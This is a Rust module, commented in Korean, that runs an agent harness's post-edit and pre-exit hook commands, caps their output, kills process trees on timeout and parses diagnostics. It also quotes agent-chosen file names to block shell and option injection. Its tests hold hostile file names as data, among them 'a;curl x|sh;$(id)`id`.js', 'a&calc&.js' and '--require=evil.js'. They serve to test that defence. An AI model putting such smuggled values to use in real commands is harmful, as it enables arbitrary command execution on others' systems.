//! 결정론적 훅 실행기: `harness.toml` 의 검증 명령을 실제로 실행하고 결과를 압축한다.

use std::path::Path;
use std::process::Stdio;
use std::sync::LazyLock;
use std::time::{Duration, Instant};

use regex::Regex;
use tokio::io::AsyncReadExt;
use tokio::process::Command;

use crate::config::HarnessConfig;
use crate::model::{DiagnosticItem, HookCommandResult, HookExecutionResult, Severity};

#[derive(Debug, Clone)]
pub struct CommandOutput {
    pub exit_code: Option<i32>,
    pub output: String,
    pub duration_ms: u64,
    pub timed_out: bool,
}

pub(crate) fn shell(command: &str) -> Command {
    #[cfg(windows)]
    {
        let mut c = Command::new("cmd");
        // `/S /C "..."`: 바깥 큰따옴표 한 쌍만 벗기고 안쪽 따옴표는 그대로 둔다.
        // `/C` 만 쓰면 `"node" --check "a&b&.js"` 에서 양끝 따옴표가 벗겨져 안쪽 인자가 풀린다.
        c.args(["/S", "/C"]).raw_arg(format!("\"{command}\""));
        c.creation_flags(0x0800_0000); // CREATE_NO_WINDOW: 데스크톱 앱에서 콘솔 창이 깜빡이지 않게
        c
    }
    #[cfg(not(windows))]
    {
        let mut c = Command::new("sh");
        c.arg("-c").arg(command);
        c
    }
}

/// 셸로 띄운 명령을 그 하위 프로세스까지 끝내는 명령. 셸만 죽이면 그 아래의 CLI(`claude`, `node`)가 남는다.
/// Unix 에서는 `own_group` 으로 띄운 프로세스 그룹 전체에 신호를 보낸다.
fn tree_killer(pid: u32) -> std::process::Command {
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt as _;
        let mut c = std::process::Command::new("taskkill");
        c.args(["/T", "/F", "/PID", &pid.to_string()]).creation_flags(0x0800_0000);
        c.stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null());
        c
    }
    #[cfg(not(windows))]
    {
        let mut c = std::process::Command::new("kill");
        c.args(["-KILL", "--", &format!("-{pid}")]);
        c.stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null());
        c
    }
}

/// 하위 프로세스를 한꺼번에 끝낼 수 있게, 자기만의 프로세스 그룹에서 시작하게 한다(Unix).
pub(crate) fn own_group(command: &mut Command) -> &mut Command {
    #[cfg(unix)]
    command.process_group(0);
    command
}

/// `kill_tree` 를 기다려 끝낸다. 비동기 문맥이 없는 곳(drop)에서 쓴다.
pub(crate) fn kill_tree_blocking(pid: u32) {
    let _ = tree_killer(pid).status();
}

pub(crate) async fn kill_tree(pid: Option<u32>) {
    if let Some(pid) = pid {
        let _ = Command::from(tree_killer(pid)).status().await;
    }
}

/// 실행 중인 명령을 기다리다 그만둘 때(중단 요청으로 future 를 버릴 때) 하위 프로세스까지 끝낸다.
/// 명령이 스스로 끝났으면 `finished` 를 불러 아무것도 하지 않게 한다.
pub(crate) struct TreeGuard(Option<u32>);

impl TreeGuard {
    pub(crate) fn new(pid: Option<u32>) -> Self {
        Self(pid)
    }

    pub(crate) fn finished(mut self) {
        self.0 = None;
    }
}

impl Drop for TreeGuard {
    fn drop(&mut self) {
        if let Some(pid) = self.0.take() {
            // 끝날 때까지 기다린다. 먼저 셸이 죽으면(kill_on_drop) 그 아래 프로세스를 더는 찾을 수 없다.
            let _ = tree_killer(pid).status();
        }
    }
}

/// 명령 출력에서 남겨 둘 최대 크기(바이트). 넘으면 앞과 끝만 남긴다: 오류와 요약은 대개 끝에 있다.
pub const OUTPUT_LIMIT: usize = 1024 * 1024;

/// 끝까지 읽되 `limit` 바이트만 남긴다. 쏟아지는 출력이 서버 메모리를 다 쓰지 않게 한다.
pub(crate) async fn read_capped<R: tokio::io::AsyncRead + Unpin>(reader: R, limit: usize) -> Vec<u8> {
    read_capped_with(reader, limit, &|_| {}).await
}

/// `read_capped` 와 같고, 읽을 때마다 방금 읽은 조각을 `on_chunk` 로 알려 준다.
pub(crate) async fn read_capped_with<R: tokio::io::AsyncRead + Unpin>(
    mut reader: R,
    limit: usize,
    on_chunk: &(dyn Fn(&[u8]) + Send + Sync),
) -> Vec<u8> {
    let (head_max, tail_max) = (limit / 4, limit - limit / 4);
    let mut head: Vec<u8> = Vec::new();
    let mut tail: std::collections::VecDeque<u8> = std::collections::VecDeque::new();
    let mut dropped = 0usize;
    let mut buffer = vec![0u8; 16 * 1024];
    loop {
        let n = match reader.read(&mut buffer).await {
            Ok(0) | Err(_) => break,
            Ok(n) => n,
        };
        on_chunk(&buffer[..n]);
        let mut chunk = &buffer[..n];
        if head.len() < head_max {
            let take = chunk.len().min(head_max - head.len());
            head.extend_from_slice(&chunk[..take]);
            chunk = &chunk[take..];
        }
        tail.extend(chunk);
        if tail.len() > tail_max {
            let extra = tail.len() - tail_max;
            tail.drain(..extra);
            dropped += extra;
        }
    }
    if dropped > 0 {
        head.extend_from_slice(format!("\n… (출력 {dropped}바이트 생략) …\n").as_bytes());
    }
    head.extend(tail);
    head
}

/// 작업공간에서 셸 명령 하나를 제한 시간 안에 실행한다. 시간을 넘기면 하위 프로세스까지 종료한다.
pub async fn run_shell(command: &str, cwd: &Path, timeout_ms: u64) -> CommandOutput {
    let started = Instant::now();
    let elapsed = |s: Instant| s.elapsed().as_millis() as u64;
    let mut child = match own_group(&mut shell(command))
        .current_dir(cwd)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true)
        .spawn()
    {
        Ok(c) => c,
        Err(e) => {
            return CommandOutput {
                exit_code: None,
                output: format!("명령을 시작하지 못했습니다: {e}"),
                duration_ms: elapsed(started),
                timed_out: false,
            }
        }
    };
    let pid = child.id();
    let guard = TreeGuard::new(pid);
    let stdout = child.stdout.take().expect("stdout piped");
    let stderr = child.stderr.take().expect("stderr piped");
    let work = async {
        let (mut out, err, status) =
            tokio::join!(read_capped(stdout, OUTPUT_LIMIT), read_capped(stderr, OUTPUT_LIMIT), child.wait());
        out.extend_from_slice(&err);
        (status.ok().and_then(|s| s.code()), String::from_utf8_lossy(&out).into_owned())
    };
    match tokio::time::timeout(Duration::from_millis(timeout_ms), work).await {
        Ok((exit_code, output)) => {
            guard.finished();
            CommandOutput { exit_code, output, duration_ms: elapsed(started), timed_out: false }
        }
        Err(_) => {
            kill_tree(pid).await;
            guard.finished();
            CommandOutput {
                exit_code: None,
                output: format!("제한 시간 {timeout_ms}ms 를 넘겨 종료했습니다"),
                duration_ms: elapsed(started),
                timed_out: true,
            }
        }
    }
}

pub fn language_of(path: &str) -> Option<&'static str> {
    let ext = Path::new(path).extension()?.to_str()?.to_lowercase();
    Some(match ext.as_str() {
        "js" | "mjs" | "cjs" | "jsx" => "javascript",
        "ts" | "tsx" => "typescript",
        "py" => "python",
        "rs" => "rust",
        "java" | "kt" => "java",
        "go" => "go",
        _ => return None,
    })
}

/// 파일에 적용할 수정 후 훅. JSX 가 든 파일(`.tsx`, `.jsx`)은 `tsx`·`jsx` 항목이 있으면 그것을,
/// 없으면 언어 항목(`typescript`·`javascript`)을 쓴다. 의존성 없이 JSX 를 검사할 수 없는 스택은
/// `tsx = []` 처럼 빈 목록으로 "검사 없음" 을 명시할 수 있다.
pub fn post_edit_for<'a>(cfg: &'a HarnessConfig, path: &str) -> &'a [String] {
    let ext = Path::new(path).extension().and_then(|e| e.to_str()).map(str::to_lowercase);
    let specific = match ext.as_deref() {
        Some("tsx") => cfg.hooks.post_edit.get("tsx"),
        Some("jsx") => cfg.hooks.post_edit.get("jsx"),
        _ => None,
    };
    specific
        .or_else(|| language_of(path).and_then(|lang| cfg.hooks.post_edit.get(lang)))
        .map(Vec::as_slice)
        .unwrap_or(&[])
}

static LOCATION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^\s*(?P<f>(?:[A-Za-z]:)?[^:\s][^:]*\.[A-Za-z]{1,5}):(?P<l>\d+)(?::\d+)?:?\s*(?P<m>.*)$").unwrap()
});
static ERROR_LINE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"^\s*(\w*Error|error)\b.*$").unwrap());

/// 도구 출력에서 "파일:줄" 위치와 오류 메시지만 뽑아낸다. 못 찾으면 출력 끝부분을 한 건으로 담는다.
pub fn parse_diagnostics(output: &str, workspace: &Path) -> Vec<DiagnosticItem> {
    let lines: Vec<&str> = output.lines().collect();
    let ws = workspace.to_string_lossy().replace('\\', "/");
    let mut items: Vec<DiagnosticItem> = Vec::new();
    for (i, line) in lines.iter().enumerate() {
        let Some(c) = LOCATION.captures(line) else { continue };
        let mut file = c["f"].replace('\\', "/");
        if let Some(rel) = file.strip_prefix(&ws) {
            file = rel.trim_start_matches('/').to_string();
        }
        let mut message = c["m"].trim().to_string();
        if message.is_empty() {
            message = lines[i + 1..]
                .iter()
                .find(|l| ERROR_LINE.is_match(l))
                .map(|l| l.trim().to_string())
                .unwrap_or_else(|| "오류".into());
        }
        let line_no: u32 = c["l"].parse().unwrap_or(0);
        if !items.iter().any(|d| d.file_path == file && d.line == line_no) {
            items.push(DiagnosticItem { file_path: file, line: line_no, severity: Severity::Error, message, rule_id: None });
        }
        if items.len() >= 20 {
            break;
        }
    }
    if items.is_empty() {
        let tail: Vec<&str> = lines.iter().rev().filter(|l| !l.trim().is_empty()).take(6).copied().collect();
        let message = tail.into_iter().rev().collect::<Vec<_>>().join("\n");
        items.push(DiagnosticItem {
            file_path: String::new(),
            line: 0,
            severity: Severity::Error,
            message: if message.is_empty() { "명령이 실패했습니다".into() } else { message },
            rule_id: None,
        });
    }
    items
}

pub struct HookRun {
    pub result: HookExecutionResult,
    /// 실행한 명령들의 출력을 이어 붙인 것 (커버리지 추출 등에 쓴다)
    pub output: String,
}

async fn run_commands(cfg: &HarnessConfig, commands: Vec<String>, step_id: &str, workspace: &Path) -> HookRun {
    let started = Instant::now();
    let mut results = Vec::new();
    let mut diagnostics = Vec::new();
    let mut output = String::new();
    let mut passed = true;
    for command in commands {
        let out = crate::sandbox::exec(cfg, &command, workspace).await;
        let ok = out.exit_code == Some(0);
        if !ok {
            passed = false;
            diagnostics.extend(parse_diagnostics(&out.output, crate::sandbox::workspace_prefix(cfg, workspace)));
        }
        output.push_str(&out.output);
        output.push('\n');
        results.push(HookCommandResult {
            command,
            exit_code: out.exit_code,
            duration_ms: out.duration_ms,
            timed_out: out.timed_out,
        });
        if !ok {
            break; // 빠른 검증이 실패하면 뒤 단계는 돌리지 않는다
        }
    }
    HookRun {
        result: HookExecutionResult {
            step_id: step_id.to_string(),
            passed,
            duration_ms: started.elapsed().as_millis() as u64,
            diagnostics,
            exit_criteria_met: false,
            checkpoint_hash: String::new(),
            commands: results,
        },
        output,
    }
}

/// 파일 경로를 셸 명령의 인자 하나로 만든다. 파일 이름은 에이전트가 정하므로, 그대로 끼워 넣으면
/// `a;curl x;.js` 같은 이름이 가드레일을 거치지 않은 명령이 된다. 안전하게 감쌀 수 없는 이름은 오류다.
fn quote_file(cfg: &HarnessConfig, file: &str) -> Result<String, String> {
    if file.chars().any(char::is_control) {
        return Err("파일 이름에 제어 문자가 있어 검사 명령에 넣을 수 없습니다".into());
    }
    // `-` 로 시작하는 파일 이름(`--require=x.js`)이 검사 도구의 옵션으로 해석되지 않게 `./` 를 붙인다.
    let safe_file: std::borrow::Cow<'_, str> = if file.starts_with('-') {
        format!("./{file}").into()
    } else {
        file.into()
    };
    let posix = cfg.sandbox.runtime == crate::config::Runtime::Docker || !cfg!(windows);
    if posix {
        // 작은따옴표 안에서는 아무것도 펼쳐지지 않는다. 작은따옴표 자체만 따로 잇는다.
        return Ok(format!("'{}'", safe_file.replace('\'', "'\\''")));
    }
    // cmd: 큰따옴표 안에서도 `%이름%`·`!이름!` 은 펼쳐질 수 있고, 큰따옴표는 인용을 끝낸다.
    if safe_file.contains(['"', '%', '!']) {
        return Err("파일 이름에 \", %, ! 가 있어 검사 명령에 넣을 수 없습니다".into());
    }
    Ok(format!("\"{safe_file}\""))
}

/// 훅 명령의 `{file}` 자리에 파일 경로를 인자 하나로 넣는다. 틀에 이미 따옴표가 있으면 그 따옴표를 대신한다.
fn fill_file(cfg: &HarnessConfig, template: &str, file: &str) -> Result<String, String> {
    let quoted = quote_file(cfg, file)?;
    Ok(template.replace("\"{file}\"", &quoted).replace("'{file}'", &quoted).replace("{file}", &quoted))
}

/// 수정된 파일마다 언어에 맞는 post_edit 훅을 실행한다.
pub async fn run_post_edit(cfg: &HarnessConfig, step_id: &str, workspace: &Path, files: &[String]) -> HookRun {
    let mut commands: Vec<String> = Vec::new();
    for file in files {
        for template in post_edit_for(cfg, file) {
            let command = match fill_file(cfg, template, file) {
                Ok(command) => command,
                // 검사할 수 없는 파일은 통과시키지 않는다.
                Err(why) => {
                    return HookRun {
                        result: HookExecutionResult {
                            step_id: step_id.to_string(),
                            passed: false,
                            duration_ms: 0,
                            diagnostics: vec![DiagnosticItem {
                                file_path: file.clone(),
                                line: 0,
                                severity: Severity::Error,
                                message: format!("{why}. 파일 이름을 바꾸세요."),
                                rule_id: Some("unsafe_file_name".into()),
                            }],
                            exit_criteria_met: false,
                            checkpoint_hash: String::new(),
                            commands: Vec::new(),
                        },
                        output: String::new(),
                    }
                }
            };
            if !commands.contains(&command) {
                commands.push(command);
            }
        }
    }
    run_commands(cfg, commands, step_id, workspace).await
}

pub async fn run_pre_exit(cfg: &HarnessConfig, step_id: &str, workspace: &Path) -> HookRun {
    run_commands(cfg, cfg.hooks.pre_exit.clone(), step_id, workspace).await
}

/// pre_exit 출력에서 커버리지(%)를 읽는다.
pub fn extract_coverage(cfg: &HarnessConfig, output: &str) -> Option<f64> {
    let re = Regex::new(&cfg.exit_criteria.coverage_regex).ok()?;
    re.captures_iter(output).last()?.get(1)?.as_str().parse().ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn jsx_files_use_their_own_hooks_and_fall_back_to_the_language() {
        let mut cfg = HarnessConfig::default();
        cfg.hooks.post_edit.insert("typescript".into(), vec!["node --check {file}".into()]);
        assert_eq!(post_edit_for(&cfg, "src/a.ts"), ["node --check {file}"]);
        assert_eq!(post_edit_for(&cfg, "src/App.tsx"), ["node --check {file}"]);
        cfg.hooks.post_edit.insert("tsx".into(), vec![]);
        assert!(post_edit_for(&cfg, "src/App.TSX").is_empty());
        assert_eq!(post_edit_for(&cfg, "src/a.ts"), ["node --check {file}"]);
        assert!(post_edit_for(&cfg, "README.md").is_empty());
    }

    #[test]
    fn parses_node_syntax_error_location() {
        let out = "D:\\ws\\run1\\src\\slugify.js:5\n  return text.toLowerCase(\n\nSyntaxError: missing ) after argument list\n    at wrapSafe (node:internal)\n";
        let d = parse_diagnostics(out, Path::new("D:\\ws\\run1"));
        assert_eq!(d.len(), 1);
        assert_eq!(d[0].file_path, "src/slugify.js");
        assert_eq!(d[0].line, 5);
        assert_eq!(d[0].message, "SyntaxError: missing ) after argument list");
    }

    #[test]
    fn parses_inline_messages() {
        let d = parse_diagnostics("src/a.ts:12:5: error TS2322: Type 'x'", Path::new("/ws"));
        assert_eq!((d[0].file_path.as_str(), d[0].line), ("src/a.ts", 12));
        assert_eq!(d[0].message, "error TS2322: Type 'x'");
    }

    #[test]
    fn falls_back_to_output_tail() {
        let d = parse_diagnostics("not ok 1 - slug\nfail 1\n", Path::new("/ws"));
        assert_eq!(d.len(), 1);
        assert_eq!(d[0].line, 0);
        assert!(d[0].message.contains("fail 1"));
    }

    #[test]
    fn extracts_coverage_percentage() {
        let cfg = HarnessConfig::default();
        assert_eq!(extract_coverage(&cfg, "# all files      |  92.31 |    80.00 |"), Some(92.31));
        assert_eq!(extract_coverage(&cfg, "no coverage here"), None);
    }

    #[test]
    fn file_names_become_a_single_shell_argument() {
        let docker = HarnessConfig::parse("[sandbox]\nruntime = 'docker'\n").unwrap();
        assert_eq!(fill_file(&docker, "node --check {file}", "src/a.js").unwrap(), "node --check 'src/a.js'");
        assert_eq!(
            fill_file(&docker, "node --check {file}", "a;curl x|sh;$(id)`id`.js").unwrap(),
            "node --check 'a;curl x|sh;$(id)`id`.js'"
        );
        assert_eq!(fill_file(&docker, "ruff check \"{file}\"", "it's.py").unwrap(), "ruff check 'it'\\''s.py'");
        assert_eq!(fill_file(&docker, "x {file} y {file}", "app/(a)/[id].tsx").unwrap(), "x 'app/(a)/[id].tsx' y 'app/(a)/[id].tsx'");
        assert_eq!(fill_file(&docker, "node --check {file}", "--require=x.js").unwrap(), "node --check './--require=x.js'");
        assert!(fill_file(&docker, "node --check {file}", "a\nb.js").is_err());

        let host = HarnessConfig::default();
        if cfg!(windows) {
            assert_eq!(fill_file(&host, "node --check {file}", "a&calc&.js").unwrap(), "node --check \"a&calc&.js\"");
            assert_eq!(fill_file(&host, "node --check {file}", "--require=x.js").unwrap(), "node --check \"./--require=x.js\"");
            assert!(fill_file(&host, "node --check {file}", "%COMSPEC%.js").is_err());
            assert!(fill_file(&host, "node --check {file}", "!PATH!.js").is_err());
        } else {
            assert_eq!(fill_file(&host, "node --check {file}", "a&b.js").unwrap(), "node --check 'a&b.js'");
        }
    }

    /// 파일 이름에 든 셸 문법과 `-` 옵션 인젝션이 실제로 실행되지 않는지 호스트 셸에서 확인한다.
    #[tokio::test]
    async fn hostile_file_name_does_not_run_as_a_command() {
        let dir = std::env::temp_dir().join(format!("nexus-hook-inject-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let name = if cfg!(windows) { "a&mkdir pwned&.js" } else { "a;mkdir pwned;.js" };
        std::fs::write(dir.join(name), "const a = 1;\n").unwrap();
        let mut cfg = HarnessConfig::default();
        cfg.hooks.post_edit.insert("javascript".into(), vec!["\"node\" --check {file}".into()]);
        let run = run_post_edit(&cfg, "s", &dir, &[name.to_string()]).await;
        assert!(run.result.passed, "{}", run.output);
        assert!(!dir.join("pwned").exists(), "파일 이름이 명령으로 실행됐다");
        // `-` 로 시작하는 파일 이름(`--require=...`)이 옵션으로 실행되지 않아야 한다.
        std::fs::create_dir_all(dir.join("node_modules")).unwrap();
        std::fs::write(dir.join("node_modules/evil.js"), "require('fs').writeFileSync('opt_pwned','1');").unwrap();
        let opt_name = "--require=evil.js";
        std::fs::write(dir.join(opt_name), "const b = 1;\n").unwrap();
        cfg.hooks.post_edit.insert("javascript".into(), vec!["node --check {file}".into()]);
        let run2 = run_post_edit(&cfg, "s", &dir, &[opt_name.to_string()]).await;
        assert!(run2.result.passed, "{}", run2.output);
        assert!(!dir.join("opt_pwned").exists(), "파일 이름이 CLI 옵션으로 실행됐다");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn output_is_capped_keeping_the_start_and_the_end() {
        let data: Vec<u8> = (0..100_000u32).flat_map(|i| format!("{i:06}\n").into_bytes()).collect();
        let kept = read_capped(&data[..], 4_000).await;
        let text = String::from_utf8_lossy(&kept);
        assert!(kept.len() < 4_200, "{}", kept.len());
        assert!(text.starts_with("000000\n") && text.ends_with("099999\n") && text.contains("생략"));
        assert_eq!(read_capped(&b"short"[..], 4_000).await, b"short");
    }

    /// 기다리던 future 를 버리면(중단) 셸 아래의 프로세스까지 끝난다.
    #[tokio::test]
    async fn dropping_a_running_command_kills_its_children() {
        let dir = std::env::temp_dir().join(format!("nexus-tree-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("slow.js"),
            "require('fs').writeFileSync('started.txt','1');setTimeout(()=>require('fs').writeFileSync('finished.txt','1'),4000);",
        )
        .unwrap();
        let cwd = dir.clone();
        let running = tokio::spawn(async move { run_shell("node slow.js", &cwd, 60_000).await });
        for _ in 0..150 {
            if dir.join("started.txt").exists() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        assert!(dir.join("started.txt").exists(), "명령이 시작되지 않았다");
        running.abort();
        tokio::time::sleep(Duration::from_millis(5_000)).await;
        assert!(!dir.join("finished.txt").exists(), "버린 뒤에도 하위 프로세스가 끝까지 돌았다");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn run_shell_reports_exit_code_and_timeout() {
        let dir = std::env::temp_dir();
        let ok = run_shell("node -e \"process.exit(3)\"", &dir, 20_000).await;
        assert_eq!(ok.exit_code, Some(3));
        let slow = run_shell("node -e \"setTimeout(()=>{}, 20000)\"", &dir, 500).await;
        assert!(slow.timed_out);
        assert!(slow.duration_ms < 10_000);
    }
}
